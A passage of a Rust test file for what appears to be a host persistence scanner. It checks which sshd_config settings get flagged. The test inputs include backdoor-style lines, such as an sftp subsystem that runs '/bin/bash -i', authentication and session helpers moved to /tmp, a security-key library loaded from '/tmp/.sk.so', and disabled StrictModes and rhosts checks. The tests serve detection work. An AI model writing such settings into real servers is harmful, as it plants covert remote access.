    assert_eq!(subsystems("Subsystem sftp /usr/lib/openssh/sftp-server\nSubsystem sftp /bin/bash -i\n"), 0);
    assert_eq!(subsystems("Subsystem sftp /bin/bash -i\nSubsystem sftp /usr/lib/openssh/sftp-server\n"), 1);
}

#[test]
fn settings_that_change_what_sshd_runs_or_how_it_checks_a_login_are_found() {
    let found = |config: &str| -> Vec<(String, scanner::Severity)> {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/ssh/sshd_config", config);
        persistence_scan(dir.path())
            .findings
            .into_iter()
            .filter(|f| f.rule.starts_with("PERS-SSHD") && f.rule != "PERS-SSHD-PERMS")
            .map(|f| (f.rule, f.severity))
            .collect()
    };
    use scanner::Severity::{High, Medium};
    // Debian 13's own sshd_config, and the defaults written out, give nothing
    let debian = "Include /etc/ssh/sshd_config.d/*.conf\nKbdInteractiveAuthentication no\nUsePAM yes\nX11Forwarding yes\nPrintMotd no\nAcceptEnv LANG LC_* COLORTERM NO_COLOR\nSubsystem\tsftp\t/usr/lib/openssh/sftp-server\n";
    assert_eq!(found(debian), []);
    let defaults = "SshdSessionPath /usr/lib/openssh/sshd-session\nSshdAuthPath /usr/lib/openssh/sshd-auth\nSecurityKeyProvider internal\nXAuthLocation /usr/bin/xauth\nPAMServiceName sshd\nHostbasedAuthentication no\nIgnoreRhosts yes\nStrictModes yes\n";
    assert_eq!(found(defaults), []);
    for (line, rule, severity) in [
        ("SshdSessionPath /usr/local/lib/sshd-session\n", "PERS-SSHD-HELPER", High),
        ("SshdAuthPath /tmp/a\n", "PERS-SSHD-HELPER", High),
        ("PAMServiceName login\n", "PERS-SSHD-PAM-SERVICE", Medium),
        ("HostbasedAuthentication yes\n", "PERS-SSHD-HOSTBASED", Medium),
        ("IgnoreRhosts no\n", "PERS-SSHD-HOSTBASED", Medium),
        ("IgnoreRhosts shosts-only\n", "PERS-SSHD-HOSTBASED", Medium),
        ("StrictModes no\n", "PERS-SSHD-STRICTMODES", Medium),
        // 0.40.67 read neither
        ("SecurityKeyProvider /tmp/.sk.so\n", "PERS-SSHD-HELPER", High),
        ("XAuthLocation /usr/local/bin/xauth\n", "PERS-SSHD-HELPER", High),
    ] {
        assert!(found(line).contains(&(rule.to_string(), severity)), "{line:?}: {:?}", found(line));
    }
    // sshd keeps the first value: a later bad one changes nothing
    assert_eq!(found("StrictModes yes\nStrictModes no\n"), []);
}
